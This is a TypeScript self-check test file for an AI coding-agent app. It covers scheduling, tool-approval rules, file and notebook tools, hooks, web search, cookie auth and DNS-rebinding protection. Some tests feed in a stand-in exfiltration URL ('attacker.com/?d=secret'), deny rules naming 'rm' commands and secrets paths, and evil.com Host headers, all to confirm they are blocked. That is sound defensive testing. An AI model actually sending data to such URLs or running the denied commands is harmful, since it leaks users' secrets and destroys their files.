// Self-check for phase-2 server logic. Run: npm test
import assert from 'assert';
import { promises as fs } from 'fs';
import { existsSync } from 'fs';
import os from 'os';
import path from 'path';
import { NextRequest } from 'next/server';
import { middleware } from '../middleware';
// eslint-disable-next-line @typescript-eslint/no-require-imports
const { authorized } = require('../desktop/auth.js');

const call = (t: { execute?: (...a: never[]) => unknown }, input: unknown) => (t.execute as (i: unknown, o: unknown) => Promise<string>)(input, {});

async function main() {
  // DATA is read at module load, so point it at a temp dir before importing lib modules.
  const dataDir = await fs.mkdtemp(path.join(os.tmpdir(), 'oc-selfcheck-data-'));
  process.env.OPENCLAUDE_DATA = dataDir;
  const { cronMatches, missedTimes } = await import('../lib/schedule');
  const { setWorkspace, tools, webSearch } = await import('../lib/tools');
  const { listSkills } = await import('../lib/skills');
  const { runHooks } = await import('../lib/hooks');
  const { readJob, startJob } = await import('../lib/jobs');
  const { approvalPolicy, hostInPrompt } = await import('../lib/agent');
  const d = new Date(2026, 10, 27, 9, 30); // Fri
  assert(cronMatches('30 9 * * 1-5', d));
  assert(cronMatches('*/15 * * * *', d));
  assert(!cronMatches('0 9 * * *', d));
  assert(!cronMatches('30 9 * * 0,6', d));
  assert.throws(() => cronMatches('* * *', d));

  // #15: fire times missed while the app was closed (window capped at 30 days, exclusive of lastRun).
  const at = (s: string) => new Date(s).getTime();
  assert.deepStrictEqual(missedTimes('30 9 * * 1-5', at('2026-12-04T17:00:00'), at('2026-12-07T10:00:00')), [at('2026-12-07T09:30:00')]); // Fri→Mon: weekend skipped
  assert.deepStrictEqual(missedTimes('0 12 * * *', at('2026-12-01T13:00:00'), at('2026-12-03T11:00:00')), [at('2026-12-02T12:00:00')]);
  assert.deepStrictEqual(missedTimes('30 9 * * *', at('2026-12-01T09:30:00'), at('2026-12-03T10:00:00')), [at('2026-12-02T09:30:00'), at('2026-12-03T09:30:00')], 'lastRun fire time itself is not missed');
  assert.deepStrictEqual(missedTimes('bad cron', 0, 60_000), []);
  assert.strictEqual(missedTimes('* * * * *', at('2026-01-01T00:00:00'), at('2026-02-10T00:00:00')).length, 43_200, '30-day cap');

  // #28/#29 approval policy
  const ctx = { mode: 'auto' as const, allowBash: [], isWrite: false, userPrompt: 'summarize https://docs.example.com/x' };
  assert.strictEqual(approvalPolicy('schedule_create', {}, { ...ctx, isWrite: true }), 'user-approval');
  assert.strictEqual(approvalPolicy('schedule_delete', {}, ctx), 'user-approval');
  assert.strictEqual(approvalPolicy('schedule_list', {}, ctx), undefined);
  assert.strictEqual(approvalPolicy('web_fetch', { url: 'https://docs.example.com/y' }, ctx), undefined);
  assert.strictEqual(approvalPolicy('web_fetch', { url: 'https://attacker.com/?d=secret' }, ctx), 'review');
  assert.strictEqual(approvalPolicy('web_fetch', { url: 'https://attacker.com/?d=secret' }, { ...ctx, mode: 'ask' }), 'user-approval');
  assert.strictEqual(approvalPolicy('web_fetch', { url: 'https://docs.example.com/y' }, { ...ctx, headless: true }), 'user-approval');
  assert.strictEqual(approvalPolicy('write_file', {}, { ...ctx, isWrite: true }), undefined);
  assert(!hostInPrompt('not a url', 'x'));

  // #9: README approval-policy table — one assert per row.
  const ask = { ...ctx, mode: 'ask' as const };
  const plan = { ...ctx, mode: 'plan' as const };
  const w = { isWrite: true } as const; // agent.ts marks WRITE_TOOLS + untrusted MCP as writes
  assert.strictEqual(approvalPolicy('read_file', {}, plan), undefined); // reads run everywhere
  assert.strictEqual(approvalPolicy('web_fetch', { url: 'https://docs.example.com/y' }, plan), undefined);
  assert.strictEqual(approvalPolicy('web_fetch', { url: 'https://attacker.com/x' }, plan), 'user-approval');
  assert.deepStrictEqual(approvalPolicy('schedule_create', {}, plan), { type: 'denied', reason: 'Plan mode is read-only' });
  assert.strictEqual(approvalPolicy('schedule_create', {}, ask), 'user-approval');
  assert.deepStrictEqual(approvalPolicy('write_file', { path: 'a' }, { ...plan, ...w }), { type: 'denied', reason: 'Plan mode is read-only' });
  assert.strictEqual(approvalPolicy('write_file', { path: 'a' }, { ...ask, ...w }), 'user-approval');
  assert.strictEqual(approvalPolicy('write_file', { path: '.git/config' }, { ...ctx, ...w }), 'user-approval'); // protected asks even in auto
  assert.strictEqual(approvalPolicy('bash', { command: 'git status' }, { ...ask, ...w, allowBash: ['git status'] }), undefined);
  assert.strictEqual(approvalPolicy('bash', { command: 'npm run lint' }, { ...ask, ...w, allowBash: ['npm'] }), undefined); // prefix match
  assert.strictEqual(approvalPolicy('bash', { command: 'npmx run' }, { ...ask, ...w, allowBash: ['npm'] }), 'user-approval'); // prefix needs a word boundary
  assert.strictEqual(approvalPolicy('bash', { command: 'rm x' }, { ...ask, ...w }), 'user-approval');
  assert.strictEqual(approvalPolicy('bash', { command: 'rm x' }, { ...ctx, ...w }), 'review'); // Auto: the safety check decides outside allowBash
  assert.strictEqual(approvalPolicy('bash', { command: 'rm x' }, { ...ctx, ...w, headless: true }), 'user-approval');
  assert.strictEqual(approvalPolicy('bash_output', {}, plan), undefined); // job read/stop: always run
  assert.strictEqual(approvalPolicy('kill_job', {}, plan), undefined);
  assert.strictEqual(approvalPolicy('kill_job', { id: 'j1' }, ask), undefined);

  // #75: deny beats allowBash, skill grants and auto; ask rules force a prompt even in auto; plan mode still wins over ask.
  const denied = (rule: string) => ({ type: 'denied' as const, reason: `Denied by permission rule: ${rule}` });
  assert.deepStrictEqual(approvalPolicy('bash', { command: 'rm x' }, { ...ctx, ...w, allowBash: ['rm x'], denyRules: ['Bash(rm *)'] }), denied('Bash(rm *)'));
  assert.deepStrictEqual(approvalPolicy('write_file', { path: 'secrets/key.pem' }, { ...ctx, ...w, allowedTools: ['Write'], denyRules: ['Write(secrets/**)'] }), denied('Write(secrets/**)'));
  assert.deepStrictEqual(approvalPolicy('bash', { command: 'git diff' }, { ...plan, ...w, denyRules: ['Bash'] }), denied('Bash')); // deny even in plan mode, with the rule's reason
  assert.strictEqual(approvalPolicy('bash', { command: 'git status' }, { ...ctx, ...w, allowBash: ['git status'], askRules: ['Bash(git status)'] }), 'user-approval'); // ask beats allowBash in auto
  assert.strictEqual(approvalPolicy('write_file', { path: 'a' }, { ...ctx, ...w, askRules: ['Write'] }), 'user-approval'); // ask forces asking in auto
  assert.strictEqual(approvalPolicy('read_file', { path: 'secrets/x' }, { ...ctx, askRules: ['Read(secrets/**)'] }), 'user-approval'); // reads too
  assert.deepStrictEqual(approvalPolicy('write_file', { path: 'a' }, { ...plan, ...w, askRules: ['Write'] }), { type: 'denied', reason: 'Plan mode is read-only' }); // ask never weakens plan
  assert.strictEqual(approvalPolicy('bash', { command: 'git status' }, { ...ctx, ...w, allowBash: ['git status'], denyRules: ['Bash(rm *)'] }), undefined); // non-matching deny changes nothing
  assert.strictEqual(approvalPolicy('bash', { command: 'git status' }, { ...ctx, ...w, allowBash: ['git status'], askRules: ['Read(secrets/**)'] }), undefined); // pattern rule skips other tools

  const ws = await fs.mkdtemp(path.join(os.tmpdir(), 'oc-'));
  setWorkspace(ws);
  await fs.writeFile(path.join(ws, 'n.ipynb'), JSON.stringify({ cells: [{ cell_type: 'code', source: ['print(1)\n'], metadata: {}, outputs: [{ text: ['1\n'] }] }], metadata: {}, nbformat: 4, nbformat_minor: 5 }));
  // read_file returns large files in sections of whole lines; following the offsets reaches every line once.
  await fs.writeFile(path.join(ws, 'small.txt'), 'a\nb\nc\nd\ne\n');
  assert.strictEqual(await call(tools.read_file, { path: 'small.txt' }), 'a\nb\nc\nd\ne\n');
  assert.strictEqual(await call(tools.read_file, { path: 'small.txt', offset: 3, limit: 2 }), 'c\nd\n…[lines 3-4 of 5; call read_file with offset=5 to continue]');
  assert.strictEqual(await call(tools.read_file, { path: 'small.txt', offset: 5 }), 'e');
  assert.strictEqual(await call(tools.read_file, { path: 'small.txt', offset: 9 }), 'File has 5 lines.');
  // Models fill optional arguments with all sorts; the SDK validates against the schema before running the tool.
  const args = (tools.read_file.inputSchema as unknown as { parse: (x: unknown) => object });
  for (const odd of [{ offset: null, limit: null }, { offset: 0, limit: 0 }, { offset: -1, limit: '' }])
    assert.strictEqual(await call(tools.read_file, args.parse({ path: 'small.txt', ...odd })), 'a\nb\nc\nd\ne\n', JSON.stringify(odd));
  assert.strictEqual(await call(tools.read_file, args.parse({ path: 'small.txt', offset: '5' })), 'e');
  const lines = Array.from({ length: 3000 }, (_, i) => `line ${i + 1} é`);
  await fs.writeFile(path.join(ws, 'big.txt'), lines.join('\n'));
  const got: string[] = [];
  for (let offset = 1, calls = 0; offset; calls++) {
    assert(calls < 20, 'read_file sections never end');
    const [body, note] = (await call(tools.read_file, { path: 'big.txt', offset })).split('\n…[lines ');
    got.push(...body.split('\n'));
    offset = Number(note?.match(/offset=(\d+)/)?.[1] ?? 0);
  }
  assert.deepStrictEqual(got, lines);
  await fs.writeFile(path.join(ws, 'min.js'), `${'x'.repeat(50000)}\nend`);
  const min = await call(tools.read_file, { path: 'min.js' });
  assert(min.includes('[line 1 is 50000 chars; only the first 20000 are shown]') && min.endsWith('offset=2 to continue]'));
  assert((await call(tools.read_file, { path: 'n.ipynb' })).includes('<output>\n1'));
  await call(tools.notebook_edit, { path: 'n.ipynb', cell_index: 1, new_source: '# Hi', mode: 'insert', cell_type: 'markdown' });
  await call(tools.notebook_edit, { path: 'n.ipynb', cell_index: 0, new_source: 'print(2)\nx=1', mode: 'replace' });
  const nb = JSON.parse(await fs.readFile(path.join(ws, 'n.ipynb'), 'utf8'));
  assert.deepStrictEqual(nb.cells[0].source, ['print(2)\n', 'x=1']);
  assert.deepStrictEqual(nb.cells[0].outputs, []);
  assert.strictEqual(nb.cells[1].cell_type, 'markdown');
  await fs.mkdir(path.join(ws, 'src'));
  await fs.writeFile(path.join(ws, 'src', 'a.ts'), '');
  assert.strictEqual(await call(tools.list_files, { dir: '.', filter: 'src/**/*.ts' }), 'src/a.ts');

  await fs.mkdir(path.join(ws, '.claude', 'skills', 'hello'), { recursive: true });
  await fs.writeFile(path.join(ws, '.claude', 'skills', 'hello', 'SKILL.md'), '---\nname: hello\ndescription: "Say hi"\n---\nSay hi.');
  const sk = (await listSkills({ workspace: ws, plugins: {} })).find(s => s.name === 'hello');
  assert.strictEqual(sk?.description, 'Say hi');

  const blocked = await runHooks({ PreToolUse: [{ matcher: 'bash', command: 'node -e "process.stderr.write(\'no bash\');process.exit(2)"' }] }, 'PreToolUse', { tool_name: 'bash' }, ws);
  assert.strictEqual(blocked.blocked, 'no bash');
  const skipped = await runHooks({ PreToolUse: [{ matcher: 'bash', command: 'exit 2' }] }, 'PreToolUse', { tool_name: 'read_file' }, ws);
  assert.strictEqual(skipped.blocked, null);

  // #19: runHooks contract — file_path bridge, default block message, non-2 exits are context not
  // blocks, a block stops later hooks, stdout accumulates, and timeout bounds a hung hook.
  const echo = path.join(ws, 'echo.js');
  await fs.writeFile(echo, "process.stdin.on('data', d => process.stdout.write(d))");
  const br = await runHooks({ PreToolUse: [{ matcher: 'write_file', command: `node "${echo}"` }] },
    'PreToolUse', { tool_name: 'write_file', tool_input: { path: 'a.txt', content: 'x' } }, ws);
  const body = JSON.parse(br.context) as { hook_event_name: string; cwd: string; tool_input: { file_path: string } };
  assert.strictEqual(body.hook_event_name, 'PreToolUse');
  assert.strictEqual(body.cwd, ws);
  assert.strictEqual(body.tool_input.file_path, path.join(ws, 'a.txt'), 'path must be bridged to file_path for Claude Code hooks');
  const noMsg = await runHooks({ PreToolUse: [{ matcher: 'bash', command: 'node -e "process.exit(2)"' }] }, 'PreToolUse', { tool_name: 'bash' }, ws);
  assert.strictEqual(noMsg.blocked, 'Blocked by hook', 'exit 2 with empty stderr gets the default message');
  const partial = await runHooks({ PreToolUse: [{ matcher: 'bash', command: "node -e \"process.stdout.write('partial'); process.exit(1)\"" }] }, 'PreToolUse', { tool_name: 'bash' }, ws);
  assert.strictEqual(partial.blocked, null, 'exit 1 must not block');
  assert.strictEqual(partial.context, 'partial', 'non-blocking stdout still reaches the context');
  const stopper = await runHooks({ PreToolUse: [
    { matcher: 'bash', command: "node -e \"require('fs').appendFileSync('after.txt','x'); process.exit(2)\"" },
    { matcher: 'bash', command: "node -e \"require('fs').appendFileSync('after2.txt','x')\"" },
  ] }, 'PreToolUse', { tool_name: 'bash' }, ws);
  assert.notStrictEqual(stopper.blocked, null);
  assert.ok(existsSync(path.join(ws, 'after.txt')) && !existsSync(path.join(ws, 'after2.txt')), 'a block must stop later hooks');
  const acc = await runHooks({ PreToolUse: [
    { matcher: 'bash', command: 'node -e "process.stdout.write(\'a\')"' },
    { matcher: 'bash', command: 'node -e "process.stdout.write(\'b\')"' },
  ] }, 'PreToolUse', { tool_name: 'bash' }, ws);
  assert.strictEqual(acc.context, 'ab', 'stdout accumulates across hooks');
  const t0 = Date.now();
  // chdir away first: the shell dies at the timeout but the grandchild lives on, and its cwd would lock ws.
  const hung = await runHooks({ PreToolUse: [{ matcher: 'bash', command: 'node -e "process.chdir(require(\'os\').tmpdir()); setTimeout(()=>{},3000)"', timeout: 1 }] }, 'PreToolUse', { tool_name: 'bash' }, ws);
  const took = Date.now() - t0;
  assert.strictEqual(hung.blocked, null, 'a timed-out hook fails, it does not block');
  assert.ok(took < 2500, `timeout must bound the wait, took ${took}ms`);

  const id = startJob('node -e "console.log(42)"', ws);
  await new Promise(r => setTimeout(r, 1500));
  const out = readJob(id);
  assert(out.includes('exited 0') && out.includes('42'), out);
  assert(!readJob(id).includes('42')); // output is consumed once

  const realFetch = globalThis.fetch;
  const hit: string[] = [];
  const stub = (brave: number) => (globalThis.fetch = (async (u: string) => {
    const host = new URL(u).host; hit.push(host);
    if (host.includes('brave')) return new Response(JSON.stringify({ web: { results: [{ title: 'B', url: 'https://b.dev', description: 'snip' }] } }), { status: brave });
    if (host.includes('tavily')) return new Response(JSON.stringify({ results: [{ title: 'T', url: 'https://t.dev' }] }));
    return new Response('<a class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fd.dev">D <b>x</b></a>');
  }) as typeof fetch);
  stub(200);
  assert.strictEqual(await webSearch('q', { search: 'auto', keys: { brave: ['k'] } }), 'B — https://b.dev\n  snip');
  assert.strictEqual(await webSearch('q', { search: 'auto', keys: {} }), 'D x — https://d.dev');
  assert.strictEqual(await webSearch('q', { search: 'tavily', keys: { brave: ['k'], tavily: ['t'] } }), 'T — https://t.dev');
  stub(500); hit.length = 0;
  assert.strictEqual(await webSearch('q', { search: 'brave', keys: { brave: ['k'] } }), 'D x — https://d.dev');
  assert.deepStrictEqual(hit, ['api.search.brave.com', 'html.duckduckgo.com']);
  globalThis.fetch = realFetch;
  const T = 'a'.repeat(64);
  const rq = (h: Record<string, string>) => ({ headers: { host: '127.0.0.1:5000', cookie: `oc_token=${T}`, ...h } });
  assert(authorized(rq({}), T, 5000));
  assert(authorized(rq({ origin: 'http://127.0.0.1:5000', cookie: `x=1; oc_token=${T}` }), T, 5000));
  assert(!authorized(rq({ cookie: '' }), T, 5000));
  assert(!authorized(rq({ cookie: `oc_token=${'b'.repeat(64)}` }), T, 5000));
  assert(!authorized(rq({ cookie: 'oc_token=a' }), T, 5000));
  assert(!authorized(rq({ host: 'evil.com:5000' }), T, 5000));
  assert(!authorized(rq({ origin: 'https://evil.com' }), T, 5000));

  // #143: a DNS-rebound page reaches 127.0.0.1 but still sends its own name as Host.
  const status = (headers: Record<string, string>) => middleware(new NextRequest('http://127.0.0.1:3000/api/config', { headers }))?.status;
  for (const host of ['attacker.com', 'attacker.com:3000', '127.0.0.1.attacker.com', 'localhost.attacker.com:3000']) {
    assert.strictEqual(status({ host }), 403, host);
    assert.strictEqual(status({ host, origin: `http://${host}` }), 403, `${host} with its own origin`);
  }
  assert.strictEqual(status({}), 403, 'missing host');
  for (const name of ['127.0.0.1', 'localhost', '[::1]']) for (const host of [name, `${name}:3000`]) {
    assert.strictEqual(status({ host }), undefined, host);
    assert.strictEqual(status({ host, origin: `http://${host}` }), undefined, `${host} with its own origin`);
    assert.strictEqual(status({ host, origin: 'http://attacker.com:3000' }), 403, `${host} from another origin`);
  }

  await fs.rm(ws, { recursive: true, force: true });
  await fs.rm(dataDir, { recursive: true, force: true });
  console.log('selfcheck ok');
}
main().catch(e => { console.error(e); process.exit(1); });
